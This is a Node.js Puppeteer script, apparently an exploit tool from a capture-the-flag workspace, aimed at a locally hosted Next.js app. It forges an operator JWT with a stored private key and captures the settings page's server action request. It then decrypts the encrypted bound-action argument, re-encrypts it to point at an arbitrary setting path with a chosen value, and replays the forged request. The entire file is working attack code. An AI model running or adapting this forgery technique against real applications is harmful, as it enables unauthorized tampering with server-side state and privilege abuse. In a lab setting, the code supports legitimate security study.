import { readFile } from 'node:fs/promises'
import { readFileSync } from 'node:fs'
import crypto from 'node:crypto'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import puppeteer from 'puppeteer-core'

const workspaceDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..')
const secretDir = path.join(workspaceDir, '.ctf-secrets')
const origin = process.env.APP_ORIGIN || 'http://localhost:13000'
const settingPath = process.argv[2]
const settingValue = process.argv[3] === undefined ? null : JSON.parse(process.argv[3])
if (!settingPath || process.argv.length > 4) throw new Error('Usage: node tools/forge_setting_action.mjs <setting-path> [json-value]')

const b64url = value => Buffer.from(value).toString('base64url')
const signingInput = `${b64url(JSON.stringify({ alg: 'RS256', typ: 'JWT' }))}.${b64url(JSON.stringify({ role: 'operator', iss: 'sitepreview', aud: 'sitepreview' }))}`
const token = `${signingInput}.${crypto.sign('RSA-SHA256', Buffer.from(signingInput), readFileSync(path.join(secretDir, 'operator-private.pem'))).toString('base64url')}`
const key = Buffer.from((await readFile(path.join(secretDir, 'server-action-key.b64'), 'utf8')).trim(), 'base64')

function decrypt(value) {
	const encoded = Buffer.from(value, 'base64')
	for (const ivLength of [16, 12]) {
		try {
			const decipher = crypto.createDecipheriv('aes-256-gcm', key, encoded.subarray(0, ivLength))
			decipher.setAuthTag(encoded.subarray(-16))
			return Buffer.concat([decipher.update(encoded.subarray(ivLength, -16)), decipher.final()])
		} catch {}
	}
	throw new Error('could not decrypt bound action')
}

function encrypt(plain) {
	const iv = crypto.randomBytes(16)
	const cipher = crypto.createCipheriv('aes-256-gcm', key, iv)
	const ciphertext = Buffer.concat([cipher.update(plain), cipher.final()])
	return Buffer.concat([iv, ciphertext, cipher.getAuthTag()]).toString('base64')
}

function getField(body, boundary, name) {
	const escaped = boundary.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
	const match = body.match(new RegExp(`name="${name}"\\r?\\n\\r?\\n([\\s\\S]*?)\\r?\\n--${escaped}`))
	if (!match) throw new Error(`multipart field ${name} not found`)
	return match[1]
}

const browser = await puppeteer.launch({ executablePath: '/usr/sbin/chromium', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] })
const page = await browser.newPage()
await page.setCookie({ name: 'token', value: token, url: origin })
let captured
await page.setRequestInterception(true)
page.on('request', request => {
	void (async () => {
		if (request.method() === 'POST' && request.headers()['next-action']) {
			captured = { url: request.url(), headers: request.headers(), body: request.postData() || '' }
		}
		await request.continue()
	})().catch(() => {})
})
await page.goto(`${origin}/settings`, { waitUntil: 'networkidle2' })
const clicked = await page.evaluate(() => {
	const button = [...document.querySelectorAll('sp-button')].find(element => element.textContent.trim() === 'Save')
	if (!button) return false
	button.click()
	return true
})
if (!clicked) throw new Error('Save button not found')
await new Promise(resolve => setTimeout(resolve, 1800))
if (!captured) throw new Error('setting action was not captured')

const boundary = captured.headers['content-type'].match(/boundary=([^;]+)/)?.[1]
if (!boundary) throw new Error('multipart boundary not found')
const bound = getField(captured.body, boundary, '1')
const actionArguments = getField(captured.body, boundary, '0')
const plain = decrypt(bound)
const actionId = captured.headers['next-action']
const rebound = Buffer.from(`${actionId}:${JSON.stringify([settingPath])}\n`)
const args = JSON.parse(actionArguments)
args[1] = settingValue
const forgedBody = captured.body
	.replace(bound, JSON.stringify(encrypt(rebound)))
	.replace(actionArguments, JSON.stringify(args))

const headers = {}
for (const name of ['accept', 'content-type', 'next-action', 'next-router-state-tree', 'next-url', 'rsc']) {
	if (captured.headers[name]) headers[name] = captured.headers[name]
}
const result = await page.evaluate(async ({ url, headers: requestHeaders, body }) => {
	const response = await fetch(url, {
		method: 'POST',
		headers: requestHeaders,
		body,
		credentials: 'include',
		cache: 'no-store',
		referrer: `${location.origin}/settings`
	})
	return { status: response.status, text: await response.text() }
}, { url: captured.url, headers, body: forgedBody })

console.log(JSON.stringify({
	requestedPath: settingPath,
	requestedValue: settingValue,
	plainBefore: plain.toString('utf8').replace(/[^\x20-\x7e\n\r\t]/g, '·'),
	httpStatus: result.status,
	responseLength: result.text.length,
	responsePrefix: result.text.slice(0, 700).replace(/\s+/g, ' ')
}, null, 2))
await browser.close()
